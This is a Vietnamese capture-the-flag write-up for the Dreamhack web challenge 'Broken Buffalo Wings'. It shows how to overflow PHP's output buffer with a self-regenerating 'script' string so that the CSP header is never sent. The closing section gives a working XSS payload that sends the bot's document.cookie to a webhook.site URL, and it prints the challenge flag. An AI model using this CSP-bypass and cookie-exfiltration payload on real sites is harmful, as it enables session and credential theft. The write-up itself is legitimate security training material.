---
{
  title: Broken Buffalo Wings,
  date: 2026-11-28,
  ctf: Dreamhack,
  category: web,
  difficulty: Silver 2,
  tags:
    [
      XSS,
      CSP Bypass,
      Filter Bypass,
      Output Buffering,
      PHP,
      Cookie Stealing,
      Source Code Review
    ]
}
---

# Đề bài
Buffalo wings, also known as hot wings or chicken wings...

https://dreamhack.io/wargame/challenges/938
# Solution
## Mục tiêu bài
Kiểm tra flag nằm đâu trong source, thấy Flag nằm trong cookie của một con bot. File `bot/bot.py`:

`read_url(argv, {"name": "flag", "value": FLAG})`

Bot là một trình duyệt Chrome tự động (selenium). Cách để kích hoạt con bot là khi bạn report một đường dẫn ở `report.php` bằng method `POST`
```php
<?php

$path = $_POST["path"] ?? "haha";
if(isset($_POST["path"])){
    $arg = escapeshellarg($path);
    $result = shell_exec("python3 ./bot/bot.py {$arg}");
}

?>
```
bot sẽ:
1. Mở `http://127.0.0.1:8000/`
2. Set cookie tên flag, giá trị là flag thật
3. Mở đường dẫn bạn gửi

![image.png](./image.png)

Vậy để lấy được flag, ta phải XSS để đọc `document.cookie`, rồi gửi ra server mà ta kiểm soát (ví dụ như [webhook.site](https://webhook.site/),...). 

## Vật cản là header `Content-Security-Policy` được thêm ở cuối `index.php`
File `index.php` cuối cùng gửi một HTTP header:
```php
$nonce = base64_encode(random_bytes(20));
$csp_header = "Content-Security-Policy: default-src 'self'; script-src *.bootstrapcdn.com 'nonce-" . $nonce . "';";
header($csp_header);
```
:::info
CSP (Content-Security-Policy) là một luật mà trình duyệt tuân theo. 
:::

Luật ở đây nói rằng chỉ cho chạy script nếu nó đến từ `*.bootstrapcdn.com`, hoặc script inline có đúng `nonce` (một chuỗi ngẫu nhiên 20 bytes được base encode). `nonce` sinh mới mỗi request bằng `random_bytes(20)` 
-> Ta không thể đoán được `nonce` nên nếu cố thử XSS, trình duyệt bot thấy không có `nonce` đúng nên chặn, không chạy được nên XSS thất bại.

=> Muốn XSS chạy thì phải làm cho header CSP đó không được gửi tới trình duyệt.

## Hiểu về "header gửi khi nào"
Cách HTTP hoạt động là một response được gửi lần lượt theo thứ tự headers trước, body sau.
```http
HTTP/1.1 200 OK
Content-Type: text/html
Content-Security-Policy: ...    
                                 
<html>...                        
```

`Headers` luôn phải đi trước `body`. Một khi byte đầu tiên của `body` đã gửi đi, `headers` coi như đã khóa cứng (không sửa, không thêm được nữa).
Và PHP không gửi ngay từng dòng `echo`. Nó gom vào một vùng nhớ đệm gọi là `output buffer`. Lý do có buffer là để vẫn còn cơ hội gọi `header($csp_header)` kể cả sau khi đã echo vài dòng

Trong `index.php` sẽ echo `comment` nếu trong `comment` có `lol` hoặc `script`, gom vào `output buffer` trước đã rồi thêm header `Content-Security-Policy` rồi mới gửi request 1 lần.
![4-image.png](./4-image.png) 
-> Đây chính là lỗ hổng của challenge này

Buffer có giới hạn kích thước, nếu ta làm cho tràn bộ nhớ đệm `output buffer` thì echo sẽ tràn thẳng ra client trong khi chưa kịp thêm `header($csp_header)`. Tức là gửi headers (những header đã set tới thời điểm đó) + phần body đã tích. Sau khoảnh khắc này, trạng thái là `"headers already sent"`. Mọi lệnh `header($csp_header)` gọi sau đó đều vô hiệu (chỉ ra một warning, không áp dụng). Nghĩa là lúc đó XSS sẽ thực hiện thành công. 

## Phương pháp làm tràn `output buffer`
Trong bài này, Dockerfile đặt:
```docker
RUN sed -i '215s/4096/8192/' /etc/php/7.4/fpm/php.ini
```
Tìm và đọc file [php.ini](https://github.com/php/php-src/blob/PHP-7.4/php.ini-production#L215) thì thấy `output_buffering = 4096`
-> Dòng 215 của `php.ini` là `output_buffering` bị đổi thành 8192 bytes.

Vậy khi tổng lượng echo vượt 8192 bytes, buffer đầy, PHP không giữ nổi nữa nên flush, tức là gửi luôn ra client những gì đang có.

## Nhắc lại về lỗ hổng trong code và cách để làm tràn vùng bộ nhớ đệm
Nhìn lại thứ tự trong index.php:

```
if (strlen($_GET['comment'])>500){
                    echo 'Too Long';
                    die();
                    
...
                       
// (A) phần xử lý comment — echo ra màn hình
if (strpos($comment, 'script') !== false){
    while (strpos($untrusted_comment, 'script') !== false) {
        echo 'Malicious string Detected !!!!!';
        $untrusted_comment = str_replace('script', '', $untrusted_comment);
        echo $untrusted_comment;
    }
}

...

// (B) set CSP header — Ở CUỐI, sau khi đã echo
header($csp_header);
```
Lỗi thiết kế ở đây là lệnh `echo` (A) chạy trước lệnh `header()` (B).

Mặc dù để tránh làm tràn thì code cũng có điều kiện là comment phải bé hơn 500 kí tự nên phần echo không thể lớn hơn 8192 bytes
```
comment ngắn → tổng echo < 8192 → buffer chưa đầy → tới (B) vẫn gửi được CSP → XSS bị chặn.
```
Nhưng ta vẫn có thể bypass điều kiện ràng buộc này, với việc ta cần ít input ra nhiều output. Đó là chỗ vòng `while` giúp ta.
```
while (strpos($untrusted_comment, 'script') !== false) {
    echo 'Malicious string Detected !!!!!';          // in 31 ký tự mỗi vòng
    $untrusted_comment = str_replace('script', '', $untrusted_comment);
    echo $untrusted_comment;                          // in phần còn lại mỗi vòng
}
```
Vòng lặp chạy chừng nào chuỗi còn chứa string `script`. Mỗi vòng xóa các string `script` và in ra thông báo và `comment` đã lược bỏ. Nếu chuỗi có nhiều `script` lồng vào nhau thì vòng chạy nhiều lần → in rất nhiều → output phình.

Mẹo quan trọng ở đây là sau khi 1 string `script` biến mất thì sẽ xuất hiện 1 string `script` mới
```
("scr" × 60) + "script" + ("ipt" × 60) + <svg onload=...>
```
Vì sao? `str_replace('script','','')` xóa `script`, nhưng khi xóa xong, các mảnh `scr` và `ipt` kề nhau dính lại thành `script` mới. Nên chuỗi tự tái tạo `script`, vòng `while` chạy đi chạy lại nhiều lần trước khi hết. Mỗi vòng lại `echo` thêm → output lên ~17KB, vượt xa `8192`.

## Xác nhận XSS
Tôi gửi payload đó qua GET và qua trình duyệt, xác nhận rằng XSS đã được kích hoạt
![3-image.png](./3-image.png)
Nhìn header của response thấy không hề có header CSP
![image](./2-image.png)

## Ghép lại thành exploit

1. Tạo token nhận dữ liệu.
2. Nhập Payload tại `report.php`:
```
path=/?comment=scrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscrscriptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptiptipt+<img%20src=x%20onerror=%22new%20Image().src='https://webhook.site/3352bb95-fc84-47d8-85e9-ed07c644c980?c='.concat(document.cookie)%22>
```
:::info
Tôi đã thử `location.href` nhưng lại không được nên thay bằng `new Image().src`:
- `new Image()` = tạo một phần tử `<img>` bằng JS, không gắn vào trang.
```
new Image().src = 'https://webhook.site/...?c=' + document.cookie
```
Gán `.src` → trình duyệt tự gửi GET request tới URL đó để tải ảnh. URL chứa cookie → cookie bị exfil. Ảnh tải hay lỗi không quan trọng, request đã đi ra.
:::
:::info
`.concat()` = hàm nối chuỗi của JavaScript, thay cho dấu `+`
Giống `'...'+document.cookie`, nhưng không có dấu `+` 
Lý do dùng: `+` trong URL query bị PHP `$_GET` decode thành dấu cách → gãy JS, phải double-encode `%252B` rắc rối. `.concat` né hết chuyện đó nên ta dùng. 
:::

![5-image.png](./5-image.png)

3. Bot mở trang với cookie flag, `onerror` chạy, đọc `document.cookie`, redirect về webhook kèm cookie.
4. Đọc webhook
![8-image.png](./8-image.png)
```
flag=DH{454e0e5672e6ae1724ad0701473768520f21b1fb3364d0ffb13dc5497027cb34} 
```
-> Flag:
`DH{454e0e5672e6ae1724ad0701473768520f21b1fb3364d0ffb13dc5497027cb34}`
